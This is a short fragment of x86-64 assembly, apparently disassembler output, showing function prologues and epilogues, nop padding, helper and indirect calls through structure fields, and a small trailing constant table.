    mov eax, dword ptr [rbp + 0x38]
.L34a7:
    mov r8, rsi
.L34aa:
    mov rcx, r12
.L34ad:
    mov rdx, qword ptr [rbx + 0x128]
.L34b4:
    mov r9, qword ptr [rbp + 0x30]
.L34b8:
    mov dword ptr [rsp + 0x20], eax
.L34bc:
    mov qword ptr [rsp + 0x30], rdx
.L34c1:
    mov rdx, r13
.L34c4:
    call .L4b
.L34c9:
    lea rsp, [rbp - 0x20]
.L34cd:
    pop rbx
.L34ce:
    pop rsi
.L34cf:
    pop r12
.L34d1:
    pop r13
.L34d3:
    pop rbp
.L34d4:
    ret
.L34d5:
    nop
.L34d6:
    nop
.L34d7:
    nop
.L34d8:
    nop
.L34d9:
    nop
.L34da:
    nop
.L34db:
    nop
.L34dc:
    nop
.L34dd:
    nop
.L34de:
    nop
.L34df:
    nop
.L34e0:
    push rbp
.L34e1:
    mov rbp, rsp
.L34e4:
    push r13
.L34e6:
    mov r13, r8
.L34e9:
    push r12
.L34eb:
    mov r12, rdx
.L34ee:
    push rbx
.L34ef:
    mov rbx, rcx
.L34f2:
    and rsp, 0xfffffffffffffff0
.L34f6:
    sub rsp, 0xa0
.L34fd:
    mov rax, qword ptr [rcx + 0x90]
.L3504:
    mov qword ptr [rsp + 0x40], rdx
.L3509:
    lea rdx, [rsp + 0x30]
.L350e:
    mov qword ptr [rsp + 0x48], r8
.L3513:
    lea r8, [rsp + 0x2c]
.L3518:
    mov dword ptr [rsp + 0x2c], 0
.L3520:
    mov qword ptr [rsp + 0x30], rax
.L3525:
    mov qword ptr [rsp + 0x38], 2
.L352e:
    call .L1a70
.L3533:
    mov edx, dword ptr [rsp + 0x2c]
.L3537:
    xor eax, eax
.L3539:
    test edx, edx
.L353b:
    jne short .L3557
.L353d:
    movzx r8d, word ptr [rbx + 0x1e0]
.L3545:
    test r8w, r8w
.L3549:
    jne short .L3568
.L354b:
    mov rdx, r13
.L354e:
    mov rcx, r12
.L3551:
    call qword ptr [rbx + 0x1d8]
.L3557:
    lea rsp, [rbp - 0x18]
.L355b:
    pop rbx
.L355c:
    pop r12
.L355e:
    pop r13
.L3560:
    pop rbp
.L3561:
    ret
.L3562:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3568:
    mov r9, qword ptr [rbx + 0x1e8]
.L356f:
    mov rdx, r13
.L3572:
    mov rcx, r12
.L3575:
    call .L51
.L357a:
    lea rsp, [rbp - 0x18]
.L357e:
    pop rbx
.L357f:
    pop r12
.L3581:
    pop r13
.L3583:
    pop rbp
.L3584:
    ret
.L3585:
    nop
.L3586:
    nop
.L3587:
    nop
.L3588:
    nop
.L3589:
    nop
.L358a:
    nop
.L358b:
    nop
.L358c:
    nop
.L358d:
    nop
.L358e:
    nop
.L358f:
    nop

/* trailing constant table: 32 bytes (all -1 / 0 pairs), kept in place for layout parity */
.Lstage_tail_data:
    .byte 0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00
    .byte 0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00
